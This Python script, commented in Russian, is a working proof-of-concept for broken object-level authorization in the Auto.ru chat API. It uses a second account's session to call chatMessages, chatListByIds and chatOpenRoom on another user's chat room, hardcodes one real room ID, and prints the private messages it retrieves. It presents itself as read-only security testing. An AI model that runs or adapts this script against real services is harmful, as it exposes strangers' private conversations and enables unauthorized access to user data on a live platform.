#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""bola_chat.py — BOLA в чате Авто.ру (только чтение, rate<=2 RPS).

  0. кто я (sessionWithUser)
  1. BASELINE: chatListLight -> свои комнаты
  2. ATTACK:   chatMessages(room_id чужой комнаты)
  3. повтор атаки (воспроизводимость) для доказательства

Никаких POST-изменяющих действий: только чтение.
"""
import json, os, sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "_tools"))
from au_client import Client

FOREIGN_ROOM = "0d114d2b32c89197ec82cf9a4ec9ff6c"  # комната #1, объявление 1133908687-a365f68e


def j(r):
    try:
        return r.json()
    except Exception:
        return None


def rooms_of(d):
    if not isinstance(d, dict):
        return []
    rooms = d.get("rooms") or d.get("chats") or d.get("items") or []
    if isinstance(rooms, dict):
        rooms = list(rooms.values())
    return [r for r in rooms if isinstance(r, dict)]


def msgs_of(d):
    if not isinstance(d, dict):
        return []
    for k in ("messages", "items", "chat_messages", "message_list"):
        m = d.get(k)
        if isinstance(m, dict):
            m = list(m.values())
        if isinstance(m, list):
            return [x for x in m if isinstance(x, dict)]
    return []


def whoami(c):
    return j(c.post("desktop-lk/sessionWithUser/", {"geo_radius": 100, "geo_id": [47]})) or {}


def main():
    c1, c2 = Client("ACC1", verbose=False), Client("ACC2", verbose=False)
    d1, d2u = whoami(c1), whoami(c2)
    print(f"ACC1 seller: auth={d1.get('auth')} id={d1.get('id')}")
    print(f"ACC2 buyer : auth={d2u.get('auth')} id={d2u.get('id')}")
    if not (d1.get("auth") and d2u.get("auth")):
        print("! нужны обе живые сессии"); return

    print("\n[1] ACC1 -> chatListLight (СВОИ комнаты продавца)")
    r = c1.post("chat/chatListLight/", {})
    dd = j(r)
    print(f"    status={r.status_code} len={len(r.text)}")
    if not isinstance(dd, dict):
        print("    resp:", r.text[:500]); return
    print(f"    keys={sorted(dd.keys())}")
    sell_ids = []
    for x in rooms_of(dd):
        rid = str(x.get("id") or x.get("room_id"))
        sell_ids.append(rid)
        subj = x.get("subject") or {}
        print(f"    - {rid} type={x.get('type')} owner={x.get('owner')} "
              f"title={str(x.get('title') or subj.get('title_v2'))[:45]}")
    print(f"    комнат у продавца: {len(sell_ids)}")
    if not sell_ids:
        print("    (нет комнат — атаковать нечего)"); return

    print("\n[2] ACC2 -> chatListLight (baseline покупателя)")
    r = c2.post("chat/chatListLight/", {})
    buy_ids = []
    dd2 = j(r)
    if isinstance(dd2, dict):
        buy_ids = [str(x.get("id") or x.get("room_id")) for x in rooms_of(dd2)]
    print(f"    status={r.status_code}, своих комнат: {len(buy_ids)} -> {buy_ids}")

    target = next((x for x in sell_ids if x not in buy_ids), None)
    if not target:
        print("! все комнаты продавца есть и у покупателя — тест невалиден"); return
    print(f"\n    ЦЕЛЬ (чужая комната продавца): {target}")

    print("\n[3] ACC2 -> chatMessages(чужая комната)")
    body = {"room_id": target, "from": 0, "count": 20, "asc": False}
    r3 = c2.post("chat/chatMessages/", body)
    d3 = j(r3)
    print(f"    status={r3.status_code} len={len(r3.text)}")
    print(f"    resp[:800]: {r3.text[:800]}")

    print("\n[4] ACC2 -> chatListByIds([чужая комната])")
    r4 = c2.post("chat/chatListByIds/", {"id": [target]})
    d4 = j(r4)
    print(f"    status={r4.status_code} len={len(r4.text)}")
    print(f"    resp[:800]: {r4.text[:800]}")

    print("\n[5] ACC2 -> chatOpenRoom(чужая комната)")
    r5 = c2.post("chat/chatOpenRoom/", {"room_id": target})
    d5 = j(r5)
    print(f"    status={r5.status_code} len={len(r5.text)}")
    print(f"    resp[:600]: {r5.text[:600]}")

    print("\n" + "=" * 68)
    hits = []
    if r3.status_code == 200 and msgs_of(d3):
        hits.append(f"chatMessages: {len(msgs_of(d3))} сообщений чужой комнаты")
    if r4.status_code == 200 and isinstance(d4, dict) and rooms_of(d4):
        hits.append(f"chatListByIds: чужая комната выдана ({len(rooms_of(d4))} шт.)")
    if r5.status_code == 200 and isinstance(d5, dict) and \
            any(k in d5 for k in ("chat", "room", "messages")):
        hits.append("chatOpenRoom: чужая комната открыта")
    if hits:
        print("BOLA ПОДТВЕРЖДЁН:")
        for h in hits:
            print("  *", h)
        if msgs_of(d3):
            print("\nПервое чужое сообщение:")
            print(json.dumps(msgs_of(d3)[0], ensure_ascii=False)[:500])
    else:
        print("Доступа к чужой комнате нет — сервер проверяет владельца.")
        print(f"  коды: messages={r3.status_code} listByIds={r4.status_code} open={r5.status_code}")
    print("=" * 68)
    print("JSONL: _session/_tmp/http/ACC2.jsonl")


if __name__ == "__main__":
    main()